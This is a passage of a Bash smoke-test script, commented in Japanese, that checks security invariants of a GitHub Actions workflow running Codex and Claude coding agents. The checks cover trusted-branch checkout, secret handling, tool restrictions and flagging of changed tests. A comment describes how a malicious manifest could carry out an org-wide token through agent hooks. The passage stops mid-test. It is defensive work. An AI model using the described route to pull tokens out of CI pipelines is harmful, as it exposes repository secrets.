# review_and_fix が BASE_SHA を render_prompt にファイルパスとして渡すことを
# 実際に実行して確かめる。値をそのまま渡すと render_prompt 内の
# read_text() が SHA 文字列をファイルパスとして開こうとして FileNotFoundError
# で落ちる回帰を検出するため、grep による文字列一致だけに頼らない。
review_and_fix_fixture="$tmpdir/review-and-fix-repo"
if init_fixture_repo "$review_and_fix_fixture" &&
   mkdir -p "$review_and_fix_fixture/.github/agent-prompts" &&
   cp "$REPO_ROOT/.github/agent-prompts/codex-implementation-fix.md" \
     "$review_and_fix_fixture/.github/agent-prompts/codex-implementation-fix.md" &&
   fixture_git -C "$review_and_fix_fixture" add -A &&
   fixture_git -C "$review_and_fix_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit -qm 'chore: base'; then
  review_and_fix_trusted_sha="$(fixture_git -C "$review_and_fix_fixture" rev-parse HEAD)"

  run_review_and_fix_fixture() {
    set -Eeuo pipefail
    local definition="$1" trusted_default_sha="$2"
    run_dir=.agent-run
    phase=fixture
    codex_timeout=1800
    mkdir -p "$run_dir"
    printf 'issue\n' >"$run_dir/issue.md"
    printf 'plan\n' >"$run_dir/final-plan.md"
    printf 'claude-review\n' >"$run_dir/claude-review.md"
    begin_phase() { phase="$1"; }
    deadline_allows() { :; }
    record_skip() { :; }
    record_fix_round() { :; }
    run_review() { review_verdict=FAIL; }
    run_logged() {
      local out="$1" err="$2"
      : >"$out"
      : >"$err"
      return 0
    }
    eval "$definition"
    review_and_fix claude
  }

  review_and_fix_output="$tmpdir/review-and-fix-output"
  review_and_fix_status=0
  run_in_fixture_repo "$review_and_fix_fixture" run_review_and_fix_fixture \
    "$review_and_fix_definition" "$review_and_fix_trusted_sha" \
    >"$review_and_fix_output" 2>&1 || review_and_fix_status=$?

  if [[ "$review_and_fix_status" -eq 0 ]] &&
     grep -Fq "$review_and_fix_trusted_sha" "$review_and_fix_fixture/.agent-run/claude-fix-prompt.md" 2>/dev/null &&
     { [[ ! -s "$review_and_fix_fixture/.agent-run/skipped-phases.md" ]] ||
       ! grep -Fq 'failed (exit' "$review_and_fix_fixture/.agent-run/skipped-phases.md"; }; then
    pass "review_and_fix はクラッシュせず BASE_SHA をファイル経由で修正プロンプトに埋め込む"
  else
    fail "review_and_fix はクラッシュせず BASE_SHA をファイル経由で修正プロンプトに埋め込む"
    cat "$review_and_fix_output" >&2
  fi
else
  fail "review_and_fix 検証用の fixture リポジトリを作成できない"
fi

if grep -Fq 'id-token: write' "$workflow_source" && \
  grep -Fq 'secrets.AGENT_AUTH_AWS_ROLE_ARN' "$workflow_source"; then
  pass "Codex subscription 認証用に GitHub OIDC を有効にする"
else
  fail "Codex subscription 認証用に GitHub OIDC を有効にする"
fi

if grep -Fq 'aws secretsmanager get-secret-value' "$codex_auth_source" && \
  grep -Fq 'aws secretsmanager put-secret-value' "$codex_auth_source" && \
  grep -Fq 'del(.tokens, .last_refresh)' "$codex_auth_source" && \
  grep -Fq 'Codex auth.json changed outside token rotation; not persisted' "$codex_auth_source"; then
  pass "Codex subscription auth.json を検証して Secrets Manager から復元・更新する"
else
  fail "Codex subscription auth.json を検証して Secrets Manager から復元・更新する"
fi

if grep -Fq 'kernel.apparmor_restrict_unprivileged_userns=0' "$workflow_source" && \
   grep -Fq 'AGENT_CONTAINER_ID' "$start_devcontainer_source" && \
   grep -Fq 'docker exec --user node "$AGENT_CONTAINER_ID"' "$codex_auth_source"; then
  pass "workflow は user namespace を許可し固定コンテナ ID から credential を読む"
else
  fail "workflow は user namespace を許可し固定コンテナ ID から credential を読む"
fi

ci_workflow_source="$REPO_ROOT/.github/workflows/ci.yml"
compose_source="$REPO_ROOT/.devcontainer/compose.yaml"
if grep -Fq 'SKIP_APM_INSTALL=1' "$ci_workflow_source" && \
   grep -Fq 'SKIP_APM_INSTALL' "$REPO_ROOT/.devcontainer/post-create.sh"; then
  pass "CI は private な APM 依存を取得できないため apm install をスキップする"
else
  fail "CI は private な APM 依存を取得できないため apm install をスキップする"
fi

if grep -Fq 'kernel.apparmor_restrict_unprivileged_userns=0' "$ci_workflow_source" && \
   grep -Fq 'AGENT_SMOKE_REQUIRE_SANDBOX=1' "$ci_workflow_source"; then
  pass "CI は sandbox probe を SKIP せず実行する"
else
  fail "CI は sandbox probe を SKIP せず実行する"
fi

if grep -Fq 'seccomp:unconfined' "$compose_source" && \
   grep -Fq 'apparmor=unconfined' "$compose_source" && \
   grep -Fq 'systempaths=unconfined' "$compose_source"; then
  pass "DevContainer は Codex bwrap に必要な security_opt を設定する"
else
  fail "DevContainer は Codex bwrap に必要な security_opt を設定する"
fi

# claude.yml はテンプレート複製先で削除され得るため、無ければ検査せず SKIP する。
claude_workflow_source="$REPO_ROOT/.github/workflows/claude.yml"
if [[ -f "$claude_workflow_source" ]]; then
  assert_apm_token_not_repo_scoped "claude.yml の APM 用 App token は特定リポジトリに限定しない" "$claude_workflow_source"

  # 権限ガードが外れると、@claude の文字列一致だけで組織全体を読める
  # App token の発行とコンテナビルドが誰でも起動できてしまう。
  if grep -Fq 'author_association' "$claude_workflow_source"; then
    pass "claude.yml は起動者の author_association を確認する"
  else
    fail "claude.yml は起動者の author_association を確認する"
  fi

  # Claude に任意 Bash を許可しないことが、ランナー上で secret に
  # egress 制限なしでアクセスできる状態の安全性を支えている前提。
  if ! grep -Fq 'claude_args' "$claude_workflow_source" && \
     ! grep -Eq 'allowedTools|allowed_tools' "$claude_workflow_source"; then
    pass "claude.yml は Claude に任意 Bash を許可しない"
  else
    fail "claude.yml は Claude に任意 Bash を許可しない"
  fi

  # pull_request_review / pull_request_review_comment は GITHUB_REF が
  # refs/pull/N/merge になるため、ref 指定の無い checkout は PR 投稿者の
  # apm.yml / apm.lock.yaml を含む。特定リポジトリに限定しない App token が
  # 存在する状態でそれを解決すると、悪意あるマニフェストが .claude/hooks/
  # 経由でトークンを持ち出せる。
  # sed の範囲抽出だと、終端の目印行が丸ごと削除された場合に EOF まで
  # 出力してしまい削除自体を検出できない (vacuous pass) ため、各行の
  # 出現順序を直接比較する。
  default_branch_ref_line="$(grep -n 'ref: ${{ github.event.repository.default_branch }}' "$claude_workflow_source" | head -1 | cut -d: -f1)"
  trusted_checkout_path_line="$(grep -n '^[[:space:]]*path: trusted-default-branch' "$claude_workflow_source" | head -1 | cut -d: -f1)"
  materialize_workdir_line="$(grep -n '^[[:space:]]*working-directory: trusted-default-branch' "$claude_workflow_source" | head -1 | cut -d: -f1)"
  apm_install_line="$(grep -n 'bin/apm" install' "$claude_workflow_source" | head -1 | cut -d: -f1)"
  if [[ -n "$default_branch_ref_line" && -n "$trusted_checkout_path_line" && \
        -n "$materialize_workdir_line" && -n "$apm_install_line" ]] && \
     (( default_branch_ref_line < materialize_workdir_line && \
        trusted_checkout_path_line < materialize_workdir_line && \
        materialize_workdir_line < apm_install_line )); then
    pass "claude.yml は APM 依存をデフォルトブランチのマニフェストから解決する"
  else
    fail "claude.yml は APM 依存をデフォルトブランチのマニフェストから解決する"
  fi
else
  echo "==> claude.yml: SKIP (file not found)"
fi

if ! grep -Fq 'CODEX_API_KEY' "$workflow_source" && \
  ! grep -Fq 'CODEX_API_KEY' "$agent_implement_source" && \
  ! grep -Fq 'CODEX_API_KEY' "$codex_auth_source"; then
  pass "CODEX_API_KEY を使わない"
else
  fail "CODEX_API_KEY を使わない"
fi

# implement ジョブが .github/scripts/ 配下を直接参照するのは、checkout直後の
# staging(cp)の1箇所だけであること。資格情報を扱う
# スクリプトを、エージェントが書き換え得る作業ツリーから実行しない不変条件を守る。
if yq -e '
    [.jobs.implement.steps[].run // "" | select(test("\\.github/scripts/"))] as $runs
    | ($runs | sort) == ([
        "cp .github/scripts/*.sh \"$RUNNER_TEMP/\""
      ] | sort)
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "implement ジョブは作業ツリーの .github/scripts/ を退避後にしか実行しない"
else
  fail "implement ジョブは作業ツリーの .github/scripts/ を退避後にしか実行しない"
fi

if yq -e '
    (.jobs.publish.needs | sort) == (["preflight", "implement"] | sort)
    and (.jobs.publish.if | test("needs\\.preflight\\.outputs\\.proceed"))
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "publishジョブはpreflightのproceed判定を継承し、スキップ時に誤発火しない"
else
  fail "publishジョブはpreflightのproceed判定を継承し、スキップ時に誤発火しない"
fi

if yq -e '
    [.jobs.publish.steps[] | select((.uses // "") | test("actions/checkout"))] as $checkouts
    | ($checkouts | length) == 1
      and ($checkouts[0].with.ref == "${{ needs.implement.outputs.trusted_sha || github.event.repository.default_branch }}")
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "publishジョブはデフォルトブランチだけをcheckoutし、エージェントが書き換えたブランチを実行しない"
else
  fail "publishジョブはデフォルトブランチだけをcheckoutし、エージェントが書き換えたブランチを実行しない"
fi

if yq -e '
    .jobs.implement.outputs.trusted_sha == "${{ steps.prepare-branch.outputs.trusted_default_sha }}"
      and (.jobs.implement.steps[] | select(.id == "prepare-branch") | (.run // "") | test("prepare-issue-branch\\.sh"))
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "publishジョブはimplementジョブが解決したtrusted SHAを再利用し、default_branchを再解決しない"
else
  fail "publishジョブはimplementジョブが解決したtrusted SHAを再利用し、default_branchを再解決しない"
fi

publish_job_yaml="$(yq '.jobs.publish' "$workflow_source")"
if [[ -n "$publish_job_yaml" &&
      "$publish_job_yaml" != *'AGENT_AUTH_AWS_ROLE_ARN'* &&
      "$publish_job_yaml" != *'CODEX_AUTH_SECRET_NAME'* &&
      "$publish_job_yaml" != *'CLAUDE_CODE_OAUTH_TOKEN'* &&
      "$publish_job_yaml" != *'id-token'* ]]; then
  pass "publishジョブはAWS/Codex/Claudeの機密情報やid-token権限を必要としない"
else
  fail "publishジョブはAWS/Codex/Claudeの機密情報やid-token権限を必要としない"
fi

if yq -e '
    .jobs.implement.concurrency.group == "codex-auth"
      and (.jobs.publish | has("concurrency") | not)
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "concurrencyはimplementジョブのみに適用し、publishジョブを直列化しない"
else
  fail "concurrencyはimplementジョブのみに適用し、publishジョブを直列化しない"
fi

if yq -e '
    [.jobs.implement.steps[] | select(.id == "push-token")] as $steps
    | ($steps | length) == 1
      and ($steps[0].if == "always()")
      and ($steps[0].with.repositories == "${{ github.event.repository.name }}")
      and ($steps[0].with."permission-contents" == "write")
      and (.jobs.implement.steps[] | select(.id == "push-results") | .env.GH_TOKEN == "${{ steps.push-token.outputs.token }}")
  ' "$workflow_source" >/dev/null 2>&1; then
  pass "pushはエージェント実行後に再発行した短命トークンを使い、ジョブ開始時トークンの失効を避ける"
else
  fail "pushはエージェント実行後に再発行した短命トークンを使い、ジョブ開始時トークンの失効を避ける"
fi

implement_step_order="$(yq '.jobs.implement.steps[] | (.id // .name)' "$workflow_source")"
push_step_index="$(printf '%s\n' "$implement_step_order" | grep -n '^"push-results"$' | head -1 | cut -d: -f1)"
upload_step_index="$(printf '%s\n' "$implement_step_order" | grep -nF 'エージェントの診断情報をアップロード' | head -1 | cut -d: -f1)"
if [[ -n "$push_step_index" && -n "$upload_step_index" && "$push_step_index" -lt "$upload_step_index" ]]; then
  pass "pushステップは診断情報アップロードより前に実行し、artifactにpush結果を含める"
else
  fail "pushステップは診断情報アップロードより前に実行し、artifactにpush結果を含める"
fi

if yq -e '.jobs.implement.outputs.pushed | test("steps\\.push-results\\.outputs\\.pushed")' "$workflow_source" >/dev/null 2>&1 &&
   grep -Fq 'AGENT_PUSHED: ${{ needs.implement.outputs.pushed }}' "$workflow_source"; then
  pass "implementのpushed出力とpublish側のAGENT_PUSHED参照が対応する"
else
  fail "implementのpushed出力とpublish側のAGENT_PUSHED参照が対応する"
fi

if grep -Fq 'source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/agent-publish-lib.sh"' "$publish_source" &&
   grep -Fq 'source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/agent-publish-lib.sh"' "$commit_push_source"; then
  pass "push/publish両エントリポイントは共有ライブラリを自身の位置基準で読み込む"
else
  fail "push/publish両エントリポイントは共有ライブラリを自身の位置基準で読み込む"
fi

source_assignments="$(sed -n '/^agent_implement_source=/p;/^publish_source=/p;/^publish_lib_source=/p;/^commit_push_source=/p;/^workflow_source=/p' "$SCRIPT_DIR/$(basename "${BASH_SOURCE[0]}")")"
resolve_sources() (
  eval "$source_assignments"
  printf '%s\n' "$agent_implement_source" "$publish_source" "$publish_lib_source" "$commit_push_source" "$workflow_source"
)

override_sources="$tmpdir/c"
default_sources="$tmpdir/t"
if [[ "$(REPO_ROOT="$default_sources" \
  AGENT_RUNNER_SOURCE="$override_sources/runner.sh" \
  AGENT_PUBLISH_SOURCE="$override_sources/publish.sh" \
  AGENT_PUBLISH_LIB_SOURCE="$override_sources/publish-lib.sh" \
  AGENT_COMMIT_PUSH_SOURCE="$override_sources/commit-push.sh" \
  AGENT_WORKFLOW_SOURCE="$override_sources/wf.yml" \
  resolve_sources)" == "$(printf '%s\n' "$override_sources/runner.sh" "$override_sources/publish.sh" "$override_sources/publish-lib.sh" "$override_sources/commit-push.sh" "$override_sources/wf.yml")" &&
      "$(AGENT_RUNNER_SOURCE= AGENT_PUBLISH_SOURCE= AGENT_PUBLISH_LIB_SOURCE= AGENT_COMMIT_PUSH_SOURCE= AGENT_WORKFLOW_SOURCE= \
        REPO_ROOT="$default_sources" resolve_sources)" == "$(printf '%s\n' "$default_sources/.github/scripts/agent-implement.sh" "$default_sources/.github/scripts/publish-agent-results.sh" "$default_sources/.github/scripts/agent-publish-lib.sh" "$default_sources/.github/scripts/commit-and-push.sh" "$default_sources/.github/workflows/agent-implement.yml")" ]]; then
  pass "smoke test は AGENT_RUNNER_SOURCE / AGENT_PUBLISH_SOURCE / AGENT_PUBLISH_LIB_SOURCE / AGENT_COMMIT_PUSH_SOURCE / AGENT_WORKFLOW_SOURCE で検査対象を差し替えられる"
else
  fail "smoke test は AGENT_RUNNER_SOURCE / AGENT_PUBLISH_SOURCE / AGENT_PUBLISH_LIB_SOURCE / AGENT_COMMIT_PUSH_SOURCE / AGENT_WORKFLOW_SOURCE で検査対象を差し替えられる"
fi

if awk '
  /^if \[\[ "\$AGENT_RESULT" != success \]\] \&\& ! have_implementation_diff; then$/ { failure_branch = NR }
  failure_branch && !failure_exit && /^  exit 0$/ { failure_exit = NR }
  /^if \[\[ -s "\$run_dir\/stopped\.md" \]\]; then$/ { stopped_branch = NR }
  stopped_branch && !stopped_exit && /^  exit 0$/ { stopped_exit = NR }
  /^: "\$\{TRUSTED_DEFAULT_SHA:\?\}"$/ { trusted_default = NR }
  END { exit !(failure_branch && failure_exit && stopped_branch && stopped_exit && trusted_default &&
               failure_branch < failure_exit && failure_exit < stopped_branch && stopped_branch < stopped_exit && stopped_exit < trusted_default) }
' "$commit_push_source"; then
  pass "失敗・no-op 結果はTRUSTED_DEFAULT_SHAなしでも停止コメントへ到達する"
else
  fail "失敗・no-op 結果はTRUSTED_DEFAULT_SHAなしでも停止コメントへ到達する"
fi

extract_failure_comment_branch() {
  awk '
    /^if \[\[ "\$AGENT_PUSHED" != true \]\] && ! have_implementation_diff; then$/ { in_failure_branch = 1 }
    in_failure_branch && /^fi$/ { exit }
    in_failure_branch { print }
  ' "$1"
}

failure_comment_branch="$(extract_failure_comment_branch "$publish_source")"
if [[ "$failure_comment_branch" == *'/actions/runs/'* ]]; then
  pass "失敗コメントにActionsログへのURLを含める"
else
  fail "失敗コメントにActionsログへのURLを含める"
fi

if [[ "$failure_comment_branch" != *'agent-run-'* ]]; then
  pass "失敗コメントで未確認の成果物を案内しない"
else
  fail "失敗コメントで未確認の成果物を案内しない"
fi

failure_branch_fixture="$tmpdir/failure-comment-branch-fixture"
printf '%s\n' \
  'if [[ "$AGENT_PUSHED" != true ]] && ! have_implementation_diff; then' \
  '  if [[ ! -s "$run_dir/failure.md" ]]; then' \
  '    printf "diagnostic\\n" >"$run_dir/failure.md"' \
  '  fi' \
  '  comment_artifact "ワークフローが失敗しました。agent-run-123" "$run_dir/failure.md"' \
  '  exit 0' \
  'fi' \
  '' \
  'unrelated_trailing_line' >"$failure_branch_fixture"
if [[ "$(extract_failure_comment_branch "$failure_branch_fixture")" == *'agent-run-123'* ]]; then
  pass "失敗分岐抽出は内側のfi後にある旧artifact案内を検出する"
else
  fail "失敗分岐抽出は内側のfi後にある旧artifact案内を検出する"
fi

if grep -Fq 'sensitive_files=' "$commit_push_source" &&
   grep -Fq 'git diff --cached --name-only "$TRUSTED_DEFAULT_SHA"' "$commit_push_source" &&
   grep -Fq 'package.json' "$commit_push_source" &&
   grep -Fq 'test_files=' "$commit_push_source" &&
   grep -Fq 'deleted_tests=' "$commit_push_source" &&
   grep -Fq -- '--diff-filter=D' "$commit_push_source" &&
   grep -Fq "'.github/**'" "$commit_push_source" &&
   grep -Fq "'scripts/**'" "$commit_push_source" &&
   grep -Fq "'test/**'" "$commit_push_source" &&
   grep -Fq "'tests/**'" "$commit_push_source"; then
  pass "publisher は設定・自動化、テスト、削除テストの3一覧を作る"
else
  fail "publisher は設定・自動化、テスト、削除テストの3一覧を作る"
fi

publisher_lists_fixture="$tmpdir/publisher-lists"
if init_fixture_repo "$publisher_lists_fixture" &&
   mkdir -p "$publisher_lists_fixture/test" "$publisher_lists_fixture/tests" "$publisher_lists_fixture/.github/workflows" &&
   printf '{}\n' >"$publisher_lists_fixture/package.json" &&
   printf 'keep\n' >"$publisher_lists_fixture/test/keep.test.js" &&
   printf 'delete\n' >"$publisher_lists_fixture/tests/delete.test.js" &&
   printf 'workflow\n' >"$publisher_lists_fixture/.github/workflows/base.yml" &&
   fixture_git -C "$publisher_lists_fixture" add -A &&
   fixture_git -C "$publisher_lists_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit -qm 'chore: base' &&
   publisher_lists_base="$(fixture_git -C "$publisher_lists_fixture" rev-parse HEAD)" &&
   printf '{"changed":true}\n' >"$publisher_lists_fixture/package.json" &&
   printf 'new\n' >"$publisher_lists_fixture/test/new.spec.js" &&
   printf 'automation\n' >"$publisher_lists_fixture/.github/workflows/new.yml" &&
   rm "$publisher_lists_fixture/tests/delete.test.js" &&
   fixture_git -C "$publisher_lists_fixture" add -A; then
  collect_publisher_lists_fixture() {
    local base_sha="$1"
    sensitive_files="$(git diff --cached --name-only "$base_sha" -- \
      package.json package-lock.json npm-shrinkwrap.json .npmrc '.github/**' 'scripts/**' \
      '.eslintrc*' 'eslint.config.*' '.prettierrc*' 'jest.config.*' 'vitest.config.*' \
      'tsconfig*.json' biome.json)"
    test_files="$(git diff --cached --name-only "$base_sha" -- \
      'test/**' 'tests/**' '**/__tests__/**' '**/*.test.*' '**/*.spec.*')"
    deleted_tests="$(git diff --cached --name-only --diff-filter=D "$base_sha" -- \
      'test/**' 'tests/**' '**/__tests__/**' '**/*.test.*' '**/*.spec.*')"
    printf '%s\n' "$sensitive_files" >"$publisher_lists_fixture/sensitive.txt"
    printf '%s\n' "$test_files" >"$publisher_lists_fixture/tests.txt"
    printf '%s\n' "$deleted_tests" >"$publisher_lists_fixture/deleted-tests.txt"
  }
  run_in_fixture_repo "$publisher_lists_fixture" collect_publisher_lists_fixture "$publisher_lists_base"
  if grep -Fxq 'package.json' "$publisher_lists_fixture/sensitive.txt" &&
     grep -Fxq '.github/workflows/new.yml' "$publisher_lists_fixture/sensitive.txt" &&
     grep -Fxq 'test/new.spec.js' "$publisher_lists_fixture/tests.txt" &&
     grep -Fxq 'tests/delete.test.js' "$publisher_lists_fixture/tests.txt" &&
     grep -Fxq 'tests/delete.test.js' "$publisher_lists_fixture/deleted-tests.txt"; then
    pass "publisher の3一覧 fixture は設定・テスト・削除テストを正しく分類する"
  else
    fail "publisher の3一覧 fixture は設定・テスト・削除テストを正しく分類する"
  fi
else
  fail "publisher 一覧検証用の fixture リポジトリを作成できない"
fi

if grep -Eq '^[[:space:]]*trap .+ ERR' "$publish_source" &&
   grep -Fq 'gh issue comment' "$publish_source" &&
   grep -Fq 'ログ:' "$publish_source" &&
   grep -Eqi '失敗フェーズ|failed phase|failure phase|failure.*phase' "$publish_source"; then
  pass "publisher の ERR trap は失敗フェーズとログURLをIssueへ通知する"
else
  fail "publisher の ERR trap は失敗フェーズとログURLをIssueへ通知する"
fi

publisher_error_definition="$(sed -n '/^on_error() {$/,/^}$/p' "$publish_source")"
publisher_error_trap_name=on_error
if [[ -z "$publisher_error_definition" ]]; then
  publisher_error_definition="$(sed -n '/^publish_error() {$/,/^}$/p' "$publish_source")"
  publisher_error_trap_name=publish_error
fi
if [[ -z "$publisher_error_definition" ]]; then
  fail "publisher ERR trap のハンドラを抽出できない"
else
  publisher_error_fixture="$tmpdir/publisher-error-trap"
  publisher_error_run_dir="$publisher_error_fixture/.agent-run"
  publisher_error_comment="$tmpdir/publisher-error-trap-comment"
  publisher_error_output="$tmpdir/publisher-error-trap-output"
  mkdir -p "$publisher_error_run_dir"
  printf 'publisher fixture log\n' >"$publisher_error_run_dir/current.log"
  run_publisher_error_fixture() {
    set -Eeuo pipefail
    pr_number=""
    ISSUE_NUMBER=4242
    GITHUB_REPOSITORY=hiroya232/aidd-template
    GITHUB_RUN_ID=123456
    GITHUB_SERVER_URL=https://github.com
    GH_TOKEN=smoke-token
    AGENT_MENTION_USER=hiroya232
    RUNNER_TEMP="$publisher_error_fixture"
    run_dir="$publisher_error_run_dir"
    phase="publish branch validation"
    failure_phase="$phase"
    failure_reason=""
    github_server_url="$GITHUB_SERVER_URL"
    comment_artifact() {
      local description="${1:-}" file="${2:-}"
      printf '%s\n' "$description" >>"$publisher_error_comment"
      [[ -f "$file" ]] && sed -n '1,120p' "$file" >>"$publisher_error_comment"
    }
    gh() {
      printf 'gh %s\n' "$*" >>"$publisher_error_comment"
      local previous=""
      for argument in "$@"; do
        if [[ "$previous" == --body-file ]]; then
          sed -n '1,120p' "$argument" >>"$publisher_error_comment"
        fi
        previous="$argument"
      done
    }
    render_fenced_text() { :; }
    eval "$publisher_error_definition"
    trap "$publisher_error_trap_name" ERR
    false
  }
  export -f run_publisher_error_fixture
  export publisher_error_fixture publisher_error_run_dir publisher_error_comment
  export publisher_error_definition publisher_error_trap_name
  bash -c run_publisher_error_fixture >"$publisher_error_output" 2>&1
  publisher_error_status=$?
  if [[ "$publisher_error_status" -ne 0 &&
        -s "$publisher_error_comment" ]] &&
     grep -Fq 'publish branch validation' "$publisher_error_comment" &&
     grep -Fq '/actions/runs/123456' "$publisher_error_comment" &&
     grep -Fq 'ログ:' "$publisher_error_comment"; then
    pass "publisher ERR trap はIssueコメント後も元のexit codeを返す"
  else
    fail "publisher ERR trap はIssueコメント後も元のexit codeを返す"
  fi
fi

publish_function_names=(gate_line render_gate_failure_reasons render_gate_results_section utf8_head compose_agent_body render_review_comment render_pr_body format_pr_title render_pr_title)
publish_function_definitions=""
publish_functions_complete=true
for function_name in "${publish_function_names[@]}"; do
  function_definition="$(sed -n "/^${function_name}() {$/,/^}$/p" "$publish_source")"
  if [[ -z "$function_definition" ]]; then
    # commit-and-push.sh / publish-agent-results.sh の共有ヘルパーは
    # agent-publish-lib.sh に定義されているため、そちらも探す。
    function_definition="$(sed -n "/^${function_name}() {$/,/^}$/p" "$publish_lib_source")"
  fi
  if [[ -z "$function_definition" ]]; then
    publish_functions_complete=false
  else
    publish_function_definitions+="$function_definition"$'\n'
  fi
done

if [[ "$publish_functions_complete" != true ]]; then
  fail "PR本文 fixture に必要な publisher 関数を抽出できない"
elif ! eval "$publish_function_definitions"; then
  fail "publisher 関数を評価できない"
else
  ISSUE_NUMBER=4242
  RUNNER_TEMP="$tmpdir"
  pr_body_limit=60000
  agent_body_limit=20000
  review_note_limit=4000
  AGENT_MENTION_USER=hiroya232
  github_server_url=https://github.com
  GITHUB_SERVER_URL=https://github.com
  GITHUB_REPOSITORY=hiroya232/aidd-template
  GITHUB_RUN_ID=987654

  render_review_comment_definition="$(sed -n '/^render_review_comment() {$/,/^}$/p' "$publish_source")"
  if [[ "$render_review_comment_definition" == *'checks_status'* &&
        "$render_review_comment_definition" == *'sensitive_files'* &&
        "$render_review_comment_definition" == *'test_files'* &&
        "$render_review_comment_definition" == *'deleted_tests'* &&
        "$render_review_comment_definition" == *'skipped_phases'* &&
        "$render_review_comment_definition" == *'review_files'* ]]; then
    pass "render_review_comment は新しい8引数の確認情報を受け取る"
  else
    fail "render_review_comment は新しい8引数の確認情報を受け取る"
  fi
  render_review_comment_in_tmpdir() (
    cd "$tmpdir" || exit 1
    render_review_comment "$@"
  )

  write_publish_fixture() {
    local fixture_root="$1" with_fix="$2"
    run_dir="$fixture_root/.agent-run"
    mkdir -p "$run_dir"
    printf '%s\n' \
      '## 概要' \
      '' \
      'Issue の要求を実装します。' \
      '' \
      '## 対応方針' \
      '' \
      '```mermaid' \
      '  A --> B' \
      '```' \
      '' \
      'Closes #1 と fixes hiroya232/agent-kit#2 は本文で無害化します。' \
      '' \
      '## 変更内容' \
      '' \
      '| 対象 | 変更 |' \
      '| --- | --- |' \
      '| publisher | 本文を生成 |' \
      '' \
      '## 検証' \
      '' \
      '- [x] スモークテスト' \
      '' \
      '## リスク・影響範囲' \
      '' \
      '追加の移行は不要です。' \
      '' \
      '## 関連' \
      '' \
      'Closes #3' \
      '' \
      '## 要確認項目' \
      '' \
      '- 設定値を確認する' \
      '- fixes GH-9 を人手で確認する' >"$run_dir/pr-body.md"
    if [[ "$with_fix" == true ]]; then
      printf 'Implementation Review and Trusted checks must not be copied.\n' >"$run_dir/claude-review.md"
      printf 'Fixture implementation plan must not be copied.\n' >"$run_dir/final-plan.md"
    fi
  }

  no_fix_root="$tmpdir/publish-no-fix"
  no_fix_body="$tmpdir/pr-no-fix.md"
  write_publish_fixture "$no_fix_root" false
  run_dir="$no_fix_root/.agent-run"
  no_fix_notes="$tmpdir/pr-no-fix-notes.md"
  no_fix_comment="$tmpdir/pr-no-fix-comment.md"
  if render_pr_body "$no_fix_body" "$no_fix_notes" &&
     render_review_comment_in_tmpdir "$no_fix_notes" 0 "" "" "" "" "" "$no_fix_comment" &&
     [[ "$(grep -nE '^## (概要|対応方針|変更内容|検証|リスク・影響範囲|関連)' "$no_fix_body" | cut -d: -f2 | sed 's/[[:space:]]*$//' | tr '\n' ' ')" == '## 概要 ## 対応方針 ## 変更内容 ## 検証 ## リスク・影響範囲 ## 関連 ' ]] &&
     ! grep -Fq '## 要確認項目' "$no_fix_body" &&
     ! grep -Eq 'Implementation Review|Trusted checks|Fixture implementation plan|Fixture fix' "$no_fix_body" &&
     [[ "$(grep -c '^## 関連' "$no_fix_body")" -eq 1 ]] &&
     [[ "$(grep -Fc 'Closes #4242' "$no_fix_body")" -eq 1 ]] &&
     [[ "$(grep -v '^$' "$no_fix_body" | tail -1)" == 'Closes #4242  ' ]] &&
     ! grep -Fq 'Closes #3' "$no_fix_body" &&
     grep -Fq 'Closes `#1`' "$no_fix_body" &&
     grep -Fq 'fixes `hiroya232/agent-kit#2`' "$no_fix_body" &&
     grep -Fq '@hiroya232 要確認項目:  ' "$no_fix_comment" &&
     grep -Fq -- '- 設定値を確認する' "$no_fix_comment" &&
     grep -Fq -- '- fixes `GH-9` を人手で確認する' "$no_fix_comment"; then
    pass "PR本文はテンプレート順・要確認コメント・安全な Closes を保つ"
  else
    fail "PR本文はテンプレート順・要確認コメント・安全な Closes を保つ"
  fi

  empty_notes="$tmpdir/render-review-empty-notes.md"
  empty_comment="$tmpdir/render-review-empty-comment.md"
  : >"$empty_notes"
  if render_review_comment_in_tmpdir "$empty_notes" 0 "" "" "" "" "" "$empty_comment" &&
     grep -Fq '@hiroya232 要確認項目はありません。  ' "$empty_comment"; then
    pass "追加の確認事項がすべて空でチェック成功なら既存の空メッセージを保つ"
  else
    fail "追加の確認事項がすべて空でチェック成功なら既存の空メッセージを保つ"
  fi

  review_notes="$tmpdir/render-review-notes.md"
  review_comment="$tmpdir/render-review-comment.md"
  skipped_phases_file="$tmpdir/render-review-skipped-phases.md"
  review_files_dir="$tmpdir/render-review-files"
  sensitive_files_file="$tmpdir/render-review-sensitive-files.md"
  test_files_file="$tmpdir/render-review-test-files.md"
  deleted_tests_file="$tmpdir/render-review-deleted-tests.md"
  printf 'NOTE_MARKER\n' >"$review_notes"
  printf 'Claude final planning: deadline budget is insufficient\n' >"$skipped_phases_file"
  mkdir -p "$review_files_dir"
  printf 'Review skipped: reviewer command failed (exit 42)\n' >"$review_files_dir/claude-review.md"
  printf 'All findings are clear.\n' >"$review_files_dir/codex-review.md"
  printf 'package.json\n.github/workflows/new.yml\n' >"$sensitive_files_file"
  printf 'test/changed.test.js\ntests/deleted.test.js\n' >"$test_files_file"
  printf 'tests/deleted.test.js\n' >"$deleted_tests_file"
  if render_review_comment_in_tmpdir "$review_notes" 7 \
       "$sensitive_files_file" "$test_files_file" "$deleted_tests_file" \
       "$skipped_phases_file" "$review_files_dir" \
       "$review_comment" &&
     grep -Fq 'NOTE_MARKER' "$review_comment" &&
     grep -Fq 'exit 7' "$review_comment" &&
     grep -Fq 'package.json' "$review_comment" &&
     grep -Fq 'test/changed.test.js' "$review_comment" &&
     grep -Fq 'tests/deleted.test.js' "$review_comment" &&
     grep -Fq 'Claude final planning' "$review_comment" &&
     grep -Fq 'claude-review.md' "$review_comment" &&
     grep -Fq '/actions/runs/987654' "$review_comment"; then
    review_note_line="$(grep -nF 'NOTE_MARKER' "$review_comment" | head -n1 | cut -d: -f1)"
    review_check_line="$(grep -nF 'exit 7' "$review_comment" | head -n1 | cut -d: -f1)"
    review_skip_line="$(grep -nF 'Claude final planning' "$review_comment" | head -n1 | cut -d: -f1)"
